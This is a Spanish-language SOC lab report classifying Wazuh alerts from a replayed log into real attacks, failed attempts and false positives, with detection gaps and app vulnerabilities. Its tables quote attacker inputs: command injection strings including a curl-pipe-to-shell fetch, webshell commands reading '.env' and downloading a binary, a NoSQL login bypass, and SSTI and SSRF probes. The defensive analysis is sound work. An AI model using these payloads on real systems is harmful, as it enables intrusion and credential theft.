# Clasificación de eventos

Fuente: log `datos/2026-12-10T080001Zlog25458841.txt` (599 líneas, 2026-12-10 08:00:01Z–09:57:19Z, SHA-256 `fa321238…13e7`), ingerido en Wazuh 4.14.11 con las reglas `wazuh/local_rules.xml`. Las alertas usadas son las de la **segunda pasada** (tras las correcciones de reglas): 301 alertas del grupo `soc_lab`, exportadas en `evidencias/wazuh/alertas_replay2.jsonl`. Cada conclusión se ha contrastado con las líneas originales del log (campo `raw`), no solo con la alerta.

Horas en UTC (`data.log_time`). Servidores: `10.10.20.15` (apache, también SSH :22) y `10.10.20.16` (nginx). Red interna de usuarios: `192.168.10.0/24`.

Clasificaciones: **Ataque real** (hay evidencia de éxito o impacto), **Intento sin daño** (sin evidencia de éxito en el log), **Falso positivo** (alerta correcta técnicamente pero actividad legítima o sin riesgo).

## 1. Resumen

| Clasificación | Nº | Incidentes |
|---|---|---|
| Ataque real | 16 | R-01 … R-16 |
| Intento sin daño | 17 | I-01 … I-17 |
| Falso positivo | 6 | F-01 … F-06 |

Los dos incidentes más graves forman cadenas completas:

- **Cadena A (R-01, R-02):** fuerza bruta con Hydra contra `admin` → acceso al panel → exportación de 48 210 usuarios → creación de la cuenta administradora `support_svc` → desactivación de la auditoría → 20 min después, otra IP entra como `support_svc` y **purga los logs**.
- **Cadena B (R-03, R-04):** credential stuffing que obtiene la contraseña de `marta` → 8 min después otra IP entra como `marta`, sube una **webshell** (`avatar.php.jpg`), ejecuta comandos, lee `.env`, descarga un binario y el servidor `10.10.20.15` abre una conexión saliente a `203.0.113.77:4444` (shell inversa / C2).

A esto se suma un acceso **root por SSH** tras fuerza bruta (R-05). El servidor `10.10.20.15` debe considerarse comprometido.

## 2. Ataques reales

| ID | Hora (UTC) | Origen | Destino / servicio | Descripción | Impacto | Evidencia (reglas / líneas) |
|---|---|---|---|---|---|---|
| R-01 | 08:34:01–09:34:18 | 203.0.113.250 | nginx `/login`, `/admin` | Hydra: 10 × `401` y `200` en 08:34:13; `AUTH user=admin SUCCESS` 08:34:14. Reintentos 08:45 y 08:58 frenados por rate limit (`429`, `BLOCKED`). A las 09:34 vuelve con el navegador: `GET /admin/users/export?format=csv` (5 832 110 bytes, `rows=48210`), `create_user support_svc role=admin`, `audit_log disabled`. | **Crítico.** Robo de la base de usuarios, persistencia (cuenta admin nueva), evasión (auditoría desactivada). | 100127, 100240, 100219, 100254, 100253, 100251 |
| R-02 | 09:55:01–09:55:08 | 198.51.100.250 | apache `/admin/logs` | Login de `support_svc` (la cuenta creada en R-01) y `purge_logs`. | **Crítico.** Borrado de rastros; mismo actor que R-01 (usa su cuenta de persistencia). | 100252 |
| R-03 | 09:16:01–09:16:51 | 198.51.100.77 | apache `/login` | Credential stuffing: 12 usuarios distintos en 50 s, 10 fallos; **éxito para `marta` (09:16:18) y `raul` (09:16:30)**. | **Alto.** Dos cuentas comprometidas; `marta` se usa en R-04. | 100211, 100212, 100210, 100240 |
| R-04 | 09:24:01–09:24:31 | 203.0.113.77 → (salida) | apache `/profile/avatar`, `/uploads/` | Login como `marta`; sube `avatar.php.jpg` (magic `<?php`); ejecuta `id`, `uname -a`, `cat ../../../.env` (1 422 bytes), `wget …/m -O /tmp/m`. A las 09:24:31 el cortafuegos **permite** `10.10.20.15 → 203.0.113.77:4444`. | **Crítico.** Ejecución remota de código, robo de secretos (`.env`), descarga de malware y canal C2 activo. | 100231 ×2, 100122, 100322 |
| R-05 | 09:18:01–09:18:21 | 203.0.113.66 | SSH 10.10.20.15:22 | 9 contraseñas fallidas (`root`, `oracle`) y `Accepted password for root` a las 09:18:20. | **Crítico.** Acceso root al servidor. | 100302, 100303, 100301, 100240 |
| R-06 | 08:02:01–08:02:28 | 172.16.50.21 | apache `/login`, `/admin` | 8 fallos de `admin` y éxito a las 08:02:26; acto seguido `GET /admin` `200`. Origen interno pero fuera de la LAN de usuarios (172.16.50.0/24). | **Alto.** Cuenta `admin` comprometida desde la red interna (equipo comprometido o acceso VPN). | 100211, 100212, 100210 |
| R-07 | 08:12:01–08:12:16 | 203.0.113.120 | nginx `/login` | 9 × `401` y éxito de `administrator` (08:12:15). | **Alto.** Cuenta privilegiada comprometida. | 100211, 100240 |
| R-08 | 08:21:01–09:38:18 | 203.0.113.170 | apache `/login`; nginx `/api/orders` | Fuerza bruta (8 fallos) → éxito `guest` (08:21:11). A las 09:38 recorre `/api/orders/10040…10047`, todos `200`; la app marca `owner_mismatch=8`. | **Alto.** BOLA/IDOR: lectura de pedidos de otros clientes. | 100240, 100234 |
| R-09 | 09:40:01–09:45:08 | 198.51.100.141/142/143 | apache `/login`; nginx `/api/reports` | Password spraying distribuido (misma contraseña, prefijo hash `5f4dc`, 3 IP, 8 usuarios). Éxito para `sofia` desde .142 (09:40:27); la app detecta sesión concurrente con la sesión legítima de `sofia` (192.168.10.90). Descarga de informes 2020–2026: 2 481 200 bytes (línea base 9 121). | **Alto.** Cuenta comprometida y exfiltración de datos de negocio. | 100213, 100214, 100215, 100233 |
| R-10 | 09:47:01–09:47:57 | 203.0.113.199 | apache | Fatiga de MFA: `juan` con contraseña válida + 7 push denegados y aprobado al 8.º; accede a `/dashboard` y `/orders`. | **Alto.** La contraseña de `juan` ya estaba comprometida y el MFA fue eludido. | 100218, 100216, 100217, 100240 |
| R-11 | 09:14:01–09:14:07 | 198.51.100.31 | nginx `/api/auth/login`, `/api/users` | Inyección NoSQL `{"password":{"$ne":null}}` → `200` y `AUTH user=admin SUCCESS method=api_token`; después `GET /api/users` `200`. | **Alto.** Bypass de autenticación como `admin` en la API. | 100232, 100126 |
| R-12 | 09:00:01–09:00:11 | 198.51.100.14 | apache `/tools/ping` | Inyección de comandos: `;id`, `\|whoami`, `` `cat /etc/passwd` `` (respuesta 2 210 bytes frente a 512 normal), `$(curl …/x.sh\|sh)`. | **Crítico.** Ejecución de comandos y lectura de `/etc/passwd`; posible descarga de script. | 100117, 100115 ×4, 100232 |
| R-13 | 09:03:01–09:03:13 | 203.0.113.17 | nginx `/api/preview` | SSRF: `169.254.169.254/latest/meta-data/` (`200`), `…/iam/security-credentials/` (`200`, 98 bytes) y `127.0.0.1:8080/admin` (`200`, 11 982 bytes = tamaño del panel admin). `file://` y `gopher://` rechazados (`400`). | **Alto.** Acceso a metadatos de la nube (posible nombre de rol IAM) y al panel interno. | 100123, 100117 ×3, 100116 ×2, 100232 |
| R-14 | 09:08:01–09:08:10 | 203.0.113.44 | apache `/greeting` | SSTI: `{{7*7}}` reflejado como `49`; `{{config.items()}}` devuelve 4 890 bytes (normal ≈2 100). | **Alto.** Divulgación de configuración; vía a RCE. | 100113 ×3, 100232 |
| R-15 | 09:53:01–09:53:08 | 203.0.113.211 | apache `/download`, `/page` | Path traversal con doble codificación → `200`, 2 210 bytes (= tamaño de `/etc/passwd` en R-12); `php://filter` sobre `config` → `200`, 3 810 bytes. RFI bloqueado (`403`). | **Alto.** Lectura de ficheros del sistema y del código de configuración. | 100122 ×2, 100236, 100232 |
| R-16 | 08:04:01–08:55:05 | 203.0.113.52 | apache `/products` | SQLi: `OR '1'='1'` devuelve 9 822 bytes frente a 4 380; booleana `AND 1=1` (4 380) / `AND 1=2` (4 301) responde distinto → parámetro `id` inyectable. sqlmap en tres oleadas; los `UNION` dan `500`. | **Alto.** Inyección SQL confirmada; volcado parcial de datos probable. | 100119 ×3, 100118, 100127, 100236, 100237 |

Además, en los escaneos I-07 e I-08 `/api/users` responde `200` (8 122–8 231 bytes) a IP externas sin autenticación (regla 100126): **exposición de datos de usuarios** que se trata como hallazgo de vulnerabilidad (ver §5).

## 3. Intentos sin daño

| ID | Hora (UTC) | Origen | Destino / servicio | Descripción | Por qué sin daño | Evidencia |
|---|---|---|---|---|---|---|
| I-01 | 08:24:01–08:47:05 | 203.0.113.190 | apache/nginx `/search` | sqlmap; `OR '1'='1'` devuelve 6 421 bytes (normal 6 122). | Diferencia pequeña: posible inyección, **no confirmada**; verificar. | 100118, 100119, 100236 |
| I-02 | 08:31:01–08:31:05 | 203.0.113.230 | apache `/api/user` | `OR '1'='1'` → `200`; `UNION` → `500`. | Sin evidencia de datos extra; verificar. | 100119, 100118, 100236 |
| I-03 | 08:11:01–08:11:07 | 203.0.113.111 | apache `/search` | SQLi manual y sqlmap. | Todo `500` (sí revela errores no controlados). | 100118, 100237 |
| I-04 | 08:05–08:57 | 203.0.113.60, .130, .200, .240 | apache/nginx `/search`, `/profile`, `/comment` | XSS reflejado (`<script>`, `onerror`, `onload`, `javascript:`) y `POST /comment` `200` tras el payload. | El log no muestra víctimas; **riesgo de XSS almacenado en `/comment`**: verificar saneado. | 100120 ×14, 100237 |
| I-05 | 09:05:01–09:05:07 | 198.51.100.23 | apache/nginx | Log4Shell en URL y en User-Agent (también ofuscado). | Ninguna conexión saliente hacia 198.51.100.23:1389 en el cortafuegos (la única salida permitida es la de R-04). | 100111, 100232 ×2 |
| I-06 | 09:06:30–09:06:32 | 203.0.113.33 | apache `/cgi-bin/` | Shellshock en User-Agent. | `404`. | 100237 |
| I-07 | 08:08–08:53 | 203.0.113.90, .101, .141, .180, .210 | apache/nginx | Reconocimiento: Nmap NSE, gobuster, dirsearch, Nikto, masscan. | Solo descubrimiento; recursos sensibles `403/404` (salvo `/api/users`, ver §2). | 100127, 100126 |
| I-08 | 08:03–08:51 | 203.0.113.41, .220 | apache | Sondeo de `.git`, `.env`, `.bak`, `/etc/passwd`. | `403/404`. | 100124, 100121, 100237 |
| I-09 | 08:06–08:43 | 203.0.113.71 | apache `/files` | Path traversal. | `400/403`. | 100121, 100237 |
| I-10 | 08:17:01–08:17:05 | 203.0.113.150 | apache `/download` | Path traversal (`/etc/passwd`, `/etc/shadow`, `application.yml`). | `403`. | 100121, 100237 |
| I-11 | 08:19:01–08:19:06 | 203.0.113.160 | apache | Métodos HTTP `TRACE`, `PUT`, `DELETE`. | `405`. | 100237 |
| I-12 | 09:12:01–09:12:11 | 203.0.113.55 | nginx `/api/import`, `/api/session/restore` | XXE (`file:///etc/passwd`, DTD remoto) y deserialización Java (`rO0AB`). | Primera petición `200` con 612 bytes (sin contenido de `/etc/passwd` aparente); resto `500`. Verificar parser XML. | 100232 ×3 |
| I-13 | 09:27:01–09:27:08 | 203.0.113.88 | nginx `/api/admin/stats` | JWT manipulado (`alg=none`, `kid` traversal, expirado). | `401`. | 100237 |
| I-14 | 09:29:01–09:29:07 | 203.0.113.99 | apache `/redirect` | Redirección abierta a `payesw-login.example.net` (`302`) e inyección CRLF (`400`). | Sin víctimas en el log, pero **la redirección funciona**: utilizable para phishing (ver §5). | 100123 ×2, 100128, 100237 |
| I-15 | 09:20:01–09:20:18 | 198.51.100.88 | 10.10.20.15 (16 puertos) | Barrido de puertos TCP. | Todo `DROP`. | 100321, 100324, 100240 |
| I-16 | 09:31:01–09:31:13 | 198.51.100.120 | nginx `/search` | 36 peticiones en 12 s. | Rate limit (`429`, `THROTTLE`). | 100240 |
| I-17 | 08:45–08:58 | 203.0.113.250 | apache `/login` | 2.ª y 3.ª oleada de Hydra (ya con `admin` comprometido, R-01). | Bloqueadas (`429`, `BLOCKED`). | 100240, 100219 |

## 4. Falsos positivos

| ID | Hora (UTC) | Origen | Alerta | Motivo | Acción |
|---|---|---|---|---|---|
| F-01 | 09:51:01–09:51:09 | 192.168.10.5 | 100124, 100237 | Escaneo **OpenVAS autorizado**, ticket `SEC-2041`. | Confirmar ticket; excluir esa IP en ventanas de escaneo. |
| F-02 | 09:10:01–09:10:09 | 192.168.10.57 (`ana`) | 100237 (SQLI LOW) | Búsqueda legítima «select chair union jack». | Ajustar firma en la app. |
| F-03 | 09:49:01–09:49:27 | 192.168.10.132 (`pedro`) | 100211, 100212, 100219 | 5 fallos y bloqueo de cuenta desde su puesto habitual (ya había entrado a las 08:23). | Usuario que olvida la contraseña; desbloqueo por soporte. |
| F-04 | 08:39:05 | 192.168.10.180 (`manuel`) | 100211 | Un fallo y éxito a los 4 s. | Ninguna. |
| F-05 | 08:18:10 / 08:52:07 | 192.168.10.120, 192.168.10.210 | 100237 (POSSIBLE_BOLA) | IDs consecutivos desde la LAN (usuarios, pedidos). | **Candidato**: confirmar con el responsable que es un rol de soporte. |
| F-06 | 08:42:03–08:54:05 | 192.168.10.10 (`admin`) | 100255 | Acciones administrativas (`export_users`, `change_settings`, `create_user`) desde la LAN. | **Verificar con ticket de cambio**: la cuenta `admin` estaba comprometida desde las 08:02 (R-06). Si no hay ticket, pasa a Ataque real. |

Nota: la alerta de sesión concurrente de `sofia` (100215, 192.168.10.90) **no** es un falso positivo: es la sesión legítima que delata R-09.

## 5. Vulnerabilidades de la aplicación puestas de manifiesto

Inyección de comandos (`/tools/ping`), SSRF (`/api/preview`), SSTI (`/greeting`), SQLi (`/products`), path traversal con doble codificación y `php://filter` (`/download`, `/page`), subida de ficheros sin validar (`/profile/avatar`), NoSQLi en `/api/auth/login`, BOLA en `/api/orders`, `/api/users` sin autenticación, redirección abierta (`/redirect`), ausencia de bloqueo efectivo en `/login` (8–10 intentos antes de actuar) y SSH con contraseña para `root`. Además, el log de autenticación registra un **prefijo del hash de la contraseña** (`password_hash_prefix`), mala práctica que facilita correlacionar contraseñas.

## 6. Huecos de detección encontrados

- R-01, R-07 y R-08: el éxito tras fuerza bruta no dispara 100210 porque la app solo registró los `401` web, no los `AUTH FAIL`; se detectan por la alerta de la propia app (100240). Mejora: correlacionar `401` de `/login` con el `AUTH SUCCESS` siguiente.
- R-02: el login de `support_svc` desde una IP nueva no genera alerta; solo la purga. Mejora: lista de cuentas creadas recientemente.
- R-04: el login de `marta` desde 203.0.113.77, 8 min después de comprometerse en R-03, no genera alerta, y los comandos `?c=` de la webshell solo se ven por la app. Mejora: regla de «misma cuenta desde otra IP» y regla web para `/uploads/*.php*`.
- I-05 e I-06: Log4Shell y Shellshock en el **User-Agent** solo los detecta la app; la regla web mira la URL.

## 7. Limitaciones

- La correlación de Wazuh usa la hora de ingesta, no `log_time`; el log se reprodujo en ~30 s, así que las ventanas de tiempo no reflejan las reales. En la segunda pasada 100210 se asignó a `marta` (09:16:18) y en `wazuh-logtest` a `raul` (09:16:30); 100214 y 100324 saltaron dos veces. Por eso cada conclusión se basa en las líneas originales.
- El log no contiene cuerpos de respuesta: el éxito se infiere por código HTTP, tamaño y eventos de la app.
- La primera pasada (291 alertas, reglas sin corregir) sigue en el índice; el análisis usa solo la segunda (desde 2026-12-11T17:56:40Z).
